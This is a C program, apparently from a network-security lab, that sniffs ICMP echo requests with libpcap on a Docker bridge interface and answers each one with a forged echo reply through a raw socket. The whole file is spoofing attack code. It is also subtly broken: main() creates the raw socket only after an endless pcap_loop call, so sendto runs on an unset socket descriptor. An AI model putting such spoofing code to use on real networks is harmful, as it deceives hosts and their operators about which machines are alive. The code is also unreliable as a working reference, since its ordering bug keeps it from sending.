#include <pcap.h>
#include <unistd.h>
#include <stdio.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <string.h>

int sock;

unsigned short csum(unsigned short *b, int l) {
    unsigned int s = 0;
    while (l > 1) {
        s += *b++;
        l -= 2;
    }
    if (l == 1)
        s += *(unsigned char*)b;
    s = (s & 0xFFFF) + (s >> 16);
    s = (s & 0xFFFF) + (s >> 16);
    return (unsigned short)(~s);
}

void spoof(const struct ip *iph, const struct icmphdr *icmph, int len) {
    char p[1500];

    // --- IP Header ---
    struct ip *ip = (struct ip *)p;
    ip->ip_hl = 5;
    ip->ip_v = 4;
    ip->ip_p = IPPROTO_ICMP;
    ip->ip_len = htons(20+len);
    ip->ip_ttl = 64;
    ip->ip_src = iph->ip_dst;
    ip->ip_dst = iph->ip_src;
    ip->ip_sum = 0;
    ip->ip_sum = csum((unsigned short*)ip, 20);

    // --- ICMP Header ---
    struct icmphdr *icn = (struct icmphdr *)(p+20);
    memcpy(icn, icmph, len);
    icn->type = ICMP_ECHOREPLY;
    icn->checksum = 0;
    icn->checksum = csum((unsigned short*)icn, len);

    // Send
    struct sockaddr_in to = {0};
    to.sin_family = AF_INET;
    to.sin_addr = ip->ip_dst;

    sendto(sock, p, 20+len, 0, (struct sockaddr*)&to, sizeof(to));
}

void gotu(char *a, const struct pcap_pkthdr *h, const char *pkt) {
    const struct ip *iph = (const struct ip *)(pkt+14);
    if (iph->ip_p == IPPROTO_ICMP) {
        const u_char *iphl = (const u_char *)iph;
        struct icmphdr *icmph = (struct icmphdr *)(iphl + iph->ip_hl*4);
        if (icmph->type == ICMP_ECHO)
            spoof(iph, icmph, h->caplen - 14 - iph->ip_hl*4);
    }
}

int main() {
    pcap_t *f = pcap_open_live("br-ffb899247340", BUFSIZ, 1, 1000, NULL);
    pcap_loop(f, -1, gotu, NULL);
    sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    return 0;
}

